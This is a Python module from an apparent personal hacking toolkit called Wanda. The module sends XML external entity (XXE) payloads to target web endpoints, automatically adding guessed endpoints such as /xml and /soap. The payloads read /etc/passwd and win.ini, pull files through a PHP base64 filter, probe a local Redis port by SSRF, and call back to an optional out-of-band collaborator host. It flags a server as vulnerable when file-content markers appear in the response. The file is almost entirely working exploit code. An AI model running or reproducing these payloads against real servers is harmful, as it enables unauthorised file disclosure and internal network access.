# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/web_xxe.py — REPLACE. Auto-expands from findings.
import urllib.parse
import json
from core.colors import C, module, info, found, warn, err, success, divider
from core.http import get_client

MODULE_INFO = {
    "name": "web_xxe",
    "category": "web",
    "description": "XXE probe — file read, SSRF, auto-expands from findings",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {"TARGET": None, "DELAY": "0.3", "COLLAB_HOST": "", "EXPAND": "yes"}
REQUIRED = ["TARGET"]

XML_PAYLOADS = [
    ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>', "file"),
    ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><foo>&xxe;</foo>', "file"),
    ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://127.0.0.1:6379/">]><foo>&xxe;</foo>', "ssrf"),
    ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]><foo>&xxe;</foo>', "file"),
]
MARKERS = ["root:x:0:0", "daemon:x:", "[extensions]", "redis_version", "cm9vdDp4OjA6MA"]


def _marker(body):
    for m in MARKERS:
        if m in (body or ""):
            return m
    return None


def run(options, findings=None):
    given = options["TARGET"].strip()
    expand = options.get("EXPAND", "yes").lower() == "yes"
    collab = options.get("COLLAB_HOST", "").strip()
    client = get_client(findings.workspace if findings else "default")
    module("XXE PROBE")
    info(f"Input: {given}")

    if expand and findings:
        targets = findings.expand_targets(given, mode="urls")
        endpoints = set()
        for t in targets[:20]:
            p = urllib.parse.urlparse(t)
            endpoints.add(f"{p.scheme}://{p.netloc}/api/xml")
            endpoints.add(f"{p.scheme}://{p.netloc}/xml")
            endpoints.add(f"{p.scheme}://{p.netloc}/soap")
            endpoints.add(f"{p.scheme}://{p.netloc}/wsdl")
            endpoints.add(t)
        endpoints = list(endpoints)[:30]
        info(f"findings expansion: {len(endpoints)} endpoint(s)")
    else:
        endpoints = [given]

    payloads = list(XML_PAYLOADS)
    if collab:
        payloads.append(
            (f'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://{collab}/xxe">]><foo>&xxe;</foo>', "oob")
        )

    divider()
    total = 0
    for i, ep in enumerate(endpoints, 1):
        info(f"[{i}/{len(endpoints)}] {ep}")
        for payload, kind in payloads:
            r = client.post(ep, data=payload.encode(), ctype="application/xml",
                            headers={"Accept": "application/xml, */*"})
            if not r.ok:
                continue
            m = _marker(r.body)
            if m:
                found(f"XXE: {ep} ({kind}) marker={m}")
                if findings:
                    findings.add_vuln({
                        "type": "xxe_confirmed",
                        "url": ep,
                        "detail": f"{kind}: marker {m}",
                    }, severity="HIGH")
                total += 1
                break

    divider()
    success(f"XXE probe complete — {total} finding(s)")